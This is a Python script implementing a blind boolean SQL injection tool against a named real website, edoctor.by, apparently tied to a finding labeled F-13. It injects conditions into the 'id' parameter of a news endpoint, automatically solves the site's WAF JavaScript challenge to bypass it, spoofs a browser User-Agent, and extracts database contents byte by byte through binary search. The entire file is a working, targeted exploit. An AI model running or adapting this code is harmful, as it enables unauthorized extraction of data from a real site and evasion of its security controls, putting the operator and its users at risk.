"""Blind boolean SQLi oracle for edoctor.by (F-13).

Improvements over the handoff version:
  * byte-accurate extraction (full 1..255 range) so windows-1251 / Cyrillic
    values survive instead of being mangled by the 32..126 window;
  * length is resolved once per value with a binary search instead of one
    extra probe per character;
  * reconnect + backoff on transport errors.
"""
import http.client, urllib.parse, subprocess, json, sys, time, ssl, os

HOST = 'edoctor.by'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
HERE = os.path.dirname(os.path.abspath(__file__))
CHAL = os.path.join(HERE, 'chal.html')
SOLVER = os.path.join(HERE, 'solve.js')


class Client:
    def __init__(self, timeout=25):
        self.ctx = ssl.create_default_context()
        self.timeout = timeout
        self.conn = None
        self.cookies = {}
        self.challenges = 0
        self.requests = 0
        self.errors = 0
        self._connect()

    def _connect(self):
        self.conn = http.client.HTTPSConnection(HOST, timeout=self.timeout, context=self.ctx)

    def _hdrs(self, extra=None):
        h = {'User-Agent': UA, 'Accept': '*/*', 'X-Requested-With': 'XMLHttpRequest',
             'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
             'Referer': 'https://edoctor.by/', 'Connection': 'keep-alive'}
        if self.cookies:
            h['Cookie'] = '; '.join('%s=%s' % (k, v) for k, v in self.cookies.items())
        if extra:
            h.update(extra)
        return h

    def _store(self, resp):
        for k, v in resp.getheaders():
            if k.lower() == 'set-cookie':
                kv = v.split(';')[0]
                if '=' in kv:
                    n, val = kv.split('=', 1)
                    self.cookies[n.strip()] = val.strip()

    def _raw(self, method, path, body=None, extra=None):
        last = None
        for attempt in range(4):
            try:
                self.conn.request(method, path, body=body, headers=self._hdrs(extra))
                r = self.conn.getresponse()
                data = r.read()
                self._store(r)
                self.requests += 1
                return data
            except Exception as e:
                last = e
                self.errors += 1
                try:
                    self.conn.close()
                except Exception:
                    pass
                time.sleep(0.4 * (attempt + 1))
                self._connect()
        raise last

    def _solve(self, html):
        """WAF JS-challenge: the edge only issues wssplashchk for a bare GET (User-Agent only)."""
        with open(CHAL, 'wb') as fh:
            fh.write(html)
        try:
            out = subprocess.run(['node', SOLVER, CHAL], capture_output=True,
                                 text=True, timeout=30).stdout
            d = json.loads(out)
        except Exception as e:
            print('  [solve failed]', e, flush=True)
            return False
        qs = urllib.parse.urlencode([(f['name'], f['value']) for f in d['fields']])
        h = {'User-Agent': UA}
        if self.cookies:
            h['Cookie'] = '; '.join('%s=%s' % (k, v) for k, v in self.cookies.items())
        try:
            try:
                self.conn.close()
            except Exception:
                pass
            self._connect()
            self.conn.request('GET', d['action'] + '?' + qs, headers=h)
            r = self.conn.getresponse()
            r.read()
            self._store(r)
            self.requests += 1
        except Exception as e:
            print('  [challenge GET failed]', e, flush=True)
            self._connect()
        self.challenges += 1
        return True

    def request(self, method, path, body=None, extra=None):
        data = b''
        for _ in range(6):
            data = self._raw(method, path, body, extra)
            if b'n5tcm358gv5h' in data:
                self._solve(data)
                continue
            return data
        return data

    def post(self, path, fields):
        return self.request('POST', path, urllib.parse.urlencode(fields).encode())

    def news(self, idval):
        return self.post('/index.php', {'get_one_news': '1', 'id': idval}).decode('windows-1251', 'replace')

    def truthy(self, cond):
        return len(self.news('1 AND (' + cond + ')')) > 100

    def count(self, expr, hi_max=1 << 20):
        """Binary search the integer value of expr.

        The predicate is `expr >= mid`, so the search returns expr itself.
        (`expr > mid` would return expr - 1.)
        """
        lo, hi = 0, hi_max
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if self.truthy('(%s)>=%d' % (expr, mid)):
                lo = mid
            else:
                hi = mid - 1
        return lo

    def length(self, expr, hi_max=1 << 16):
        return self.count('LENGTH((%s))' % expr, hi_max)

    def extract_bytes(self, expr, maxlen=200, label='', progress_every=0):
        """Extract the raw bytes of expr, one byte at a time, via the boolean oracle.

        The scan is terminator driven: ASCII(SUBSTRING(x, pos, 1)) is 0 once pos
        runs past the end of the string, so the byte search runs over 0..255 and
        stops on 0.  That avoids a separate length probe (and the off-by-one
        that a length probe introduces).
        """
        out = bytearray()
        for pos in range(1, maxlen + 1):
            lo, hi = 0, 255
            while lo < hi:
                mid = (lo + hi) // 2
                if self.truthy('ASCII(SUBSTRING((%s),%d,1))>%d' % (expr, pos, mid)):
                    lo = mid + 1
                else:
                    hi = mid
            if lo == 0:
                break
            out.append(lo)
            if progress_every and pos % progress_every == 0:
                print('  [%s] %d/%d bytes' % (label, pos, maxlen), flush=True)
            if label and not progress_every:
                print('  [%s] %3d: %s' % (label, pos, out.decode('windows-1251', 'replace')), flush=True)
        return bytes(out)

    def extract(self, expr, maxlen=200, label=''):
        return self.extract_bytes(expr, maxlen, label).decode('windows-1251', 'replace')
